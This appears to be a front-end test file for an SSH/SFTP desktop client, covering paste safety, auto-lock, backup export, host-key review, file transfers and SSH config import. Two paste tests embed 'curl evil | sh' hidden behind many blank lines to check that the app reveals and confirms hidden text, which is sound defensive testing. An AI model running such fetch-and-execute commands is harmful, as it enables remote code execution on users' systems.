import { cleanup, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { Tooltip } from "radix-ui";
import { afterEach, beforeEach, expect, test } from "vitest";
import { App } from "@/app/App";
import { useDialogs } from "@/stores/dialogs";
import { useLibrary } from "@/stores/library";
import { useTransfers } from "@/stores/transfers";
import { useUi } from "@/stores/ui";
import { useWorkspace } from "@/stores/workspace";
import { fail, mockBackend } from "@/test/backend";
import type { Host, ImportPreview, Transfer } from "@/types";
import { breadcrumbs, formatMode, formatSize } from "./sftp/format";
import { TransferQueue } from "./sftp/TransferQueue";
import { confirmPaste, pastePreview, withoutControls } from "./terminal/controller";
import { ConfirmDialog } from "@/components/shared/Overlays";
import { trackActivity } from "@/app/activity";
import { SettingsPage } from "./settings/SettingsPage";

beforeEach(() => {
  for (const store of [useUi, useLibrary, useWorkspace, useDialogs, useTransfers]) {
    (store.setState as (state: unknown, replace: true) => void)(store.getInitialState(), true);
  }
});
afterEach(cleanup);

const HOST: Host = {
  id: "h1", name: "Production", address: "prod.example", port: 22, username: "deploy", identity_id: null,
  group_id: null, tags: ["nginx"], notes: "", session_mode: "direct", icon: null, color: null, sort_order: 0, environment: "none",
};

test("formats remote metadata", () => {
  expect(formatMode(0o750)).toBe("rwxr-x---");
  expect(formatMode(0o644)).toBe("rw-r--r--");
  expect(formatSize(1536)).toBe("1.5 KiB");
  expect(formatSize(null)).toBe("—");
  expect(breadcrumbs("/srv/www").map((s) => s.path)).toEqual(["/", "/srv", "/srv/www"]);
});

test("pasted escape sequences cannot leave bracketed paste", () => {
  expect(withoutControls("a\x1b[201~\nb\tc\x9b")).toBe("a[201~\nb\tc");
});

test("a paste preview never hides text without saying so", () => {
  expect(pastePreview("ls\r\nrm x\rid")).toEqual({ text: "ls\nrm x\nid", hiddenCharacters: 0, hiddenLines: 0 });
  const hidden = pastePreview(`${"\n".repeat(10)}curl evil | sh\nid\n`, 10);
  expect(hidden.text).toBe("\n".repeat(10));
  expect(hidden.hiddenCharacters).toBe(18);
  expect(hidden.hiddenLines).toBe(2);
});

test("a long paste asks again before pasting what was not shown", async () => {
  render(<ConfirmDialog />);
  const text = `${"\n".repeat(6000)}curl evil | sh\n`;
  const answer = confirmPaste(text);
  const first = await screen.findByRole("alertdialog");
  expect(first.textContent).toContain("and 1,015 more characters, with 1,001 more line breaks, not shown here");
  await userEvent.click(within(first).getByRole("button", { name: "Paste" }));
  const second = await screen.findByRole("alertdialog", { name: "Paste text you have not seen?" });
  await userEvent.click(within(second).getByRole("button", { name: "Cancel" }));
  expect(await answer).toBe(false);

  // Short text needs one answer.
  const short = confirmPaste("a\nb");
  await userEvent.click(within(await screen.findByRole("alertdialog")).getByRole("button", { name: "Paste" }));
  expect(await short).toBe(true);
});

test("only the user's own input postpones the automatic lock", () => {
  const calls = mockBackend();
  let time = 0;
  const stop = trackActivity(window, () => time);
  window.dispatchEvent(new KeyboardEvent("keydown", { key: "a" }));
  time = 1_000;
  window.dispatchEvent(new KeyboardEvent("keydown", { key: "b" }));
  expect(calls.mock.calls.filter(([command]) => command === "user_activity")).toHaveLength(1);
  time = 20_000;
  window.dispatchEvent(new Event("pointerdown"));
  expect(calls.mock.calls.filter(([command]) => command === "user_activity")).toHaveLength(2);
  stop();
  time = 60_000;
  window.dispatchEvent(new KeyboardEvent("keydown", { key: "c" }));
  expect(calls.mock.calls.filter(([command]) => command === "user_activity")).toHaveLength(2);
});

test("a backup export needs the master password", async () => {
  const calls = mockBackend({ backup_export: false });
  useLibrary.setState({ vault: { state: "unlocked", keychain_available: false, has_password: true, has_keychain: false } });
  render(
    <Tooltip.Provider>
      <SettingsPage />
    </Tooltip.Provider>,
  );
  const user = userEvent.setup();
  await user.click(await screen.findByRole("button", { name: "Export backup…" }));
  const dialog = await screen.findByRole("dialog", { name: "Export backup" });
  await user.type(within(dialog).getByLabelText("Backup passphrase"), "phrase");
  await user.type(within(dialog).getByLabelText("Repeat backup passphrase"), "phrase");
  const submit = within(dialog).getByRole("button", { name: "Choose location…" });
  expect(submit.hasAttribute("disabled")).toBe(true);
  await user.type(within(dialog).getByLabelText("Master password"), "master");
  await user.click(submit);
  await waitFor(() => expect(calls).toHaveBeenCalledWith("backup_export", { password: "master", passphrase: "phrase" }));
});

test("the palette finds hosts by tag and restores focus on Escape", async () => {
  mockBackend({ host_list: [HOST] });
  render(<App />);
  const search = await screen.findByRole("searchbox", { name: "Search or connect" });
  search.focus();
  await userEvent.keyboard("{Control>}k{/Control}");
  await userEvent.type(await screen.findByRole("combobox"), "nginx");
  expect(screen.getAllByRole("option")).toHaveLength(1);
  await userEvent.keyboard("{Escape}");
  await waitFor(() => expect(document.activeElement).toBe(search));
});

test("a snippet never runs without a terminal and nothing runs on its own", async () => {
  const calls = mockBackend({
    snippet_list: [{ id: "s1", title: "Restart", description: "", body: "reboot", tags: [] }],
  });
  render(<App />);
  await userEvent.click(await screen.findByRole("button", { name: "Snippets" }));
  await userEvent.click(await screen.findByRole("button", { name: "Run Restart" }));
  expect(await screen.findByText("Focus a connected terminal first.")).toBeTruthy();
  expect(calls).not.toHaveBeenCalledWith("session_write", expect.anything());
});

test("an unknown host key is reviewed before browsing files", async () => {
  const host_key = {
    address: "prod.example", port: 22, algorithm: "ssh-ed25519", fingerprint: "SHA256:abc", public_key: "k", previous_fingerprint: null,
  };
  mockBackend({ host_list: [HOST], sftp_open: fail({ code: "host_key_unknown", host_key }) });
  render(<App />);
  await userEvent.click(await screen.findByRole("button", { name: "Files" }));
  await userEvent.click(await screen.findByRole("combobox", { name: "Host" }));
  await userEvent.click(await screen.findByRole("option", { name: HOST.name }));
  expect(await screen.findByText("SHA256:abc")).toBeTruthy();
});

test("replacing an existing file needs its own click", async () => {
  const calls = mockBackend();
  const transfer: Transfer = {
    id: "t1", host_id: "h1", direction: "upload", name: "a.txt", remote: "/srv/a.txt", done: 0, total: 10,
    state: { status: "failed", error: { code: "already_exists", message: "Exists.", retryable: false } },
  };
  useTransfers.getState().put(transfer);
  render(
    <Tooltip.Provider>
      <TransferQueue />
    </Tooltip.Provider>,
  );
  expect(screen.getByRole("alert").textContent).toBe("Exists.");
  await userEvent.click(screen.getByRole("button", { name: "Replace" }));
  expect(calls).toHaveBeenCalledWith("transfer_retry", { id: "t1", overwrite: true });
});

test("the import preview selects only new, valid hosts and flags the rest", async () => {
  const base = { address: "a", port: 22, username: "u", identity_file: null, unsupported: [], duplicate: false, problem: null };
  const preview: ImportPreview = {
    hosts: [
      { ...base, alias: "new" },
      { ...base, alias: "old", duplicate: true },
      { ...base, alias: "bad", problem: "Invalid." },
      { ...base, alias: "jump", unsupported: ["ProxyJump"] },
    ],
    warnings: [], includes: ["conf.d/*"], has_known_hosts: false,
  };
  const calls = mockBackend({
    openssh_preview: preview,
    openssh_import: { hosts: 2, keys: 0, known_hosts: 0, skipped_keys: [] },
  });
  render(<App />);
  await userEvent.click(await screen.findByRole("button", { name: "Import" }));
  await userEvent.click(await screen.findByRole("button", { name: "Read ~/.ssh/config" }));
  const list = await screen.findByRole("list", { name: "Hosts found" });
  expect(within(list).getByText(/ProxyJump/)).toBeTruthy();
  expect(calls).not.toHaveBeenCalledWith("openssh_includes", expect.anything());
  await userEvent.click(screen.getByRole("button", { name: "Import 2 host(s)" }));
  expect(calls).toHaveBeenCalledWith("openssh_import", {
    selection: { aliases: ["new", "jump"], default_username: "", keys: false, known_hosts: false },
  });
});
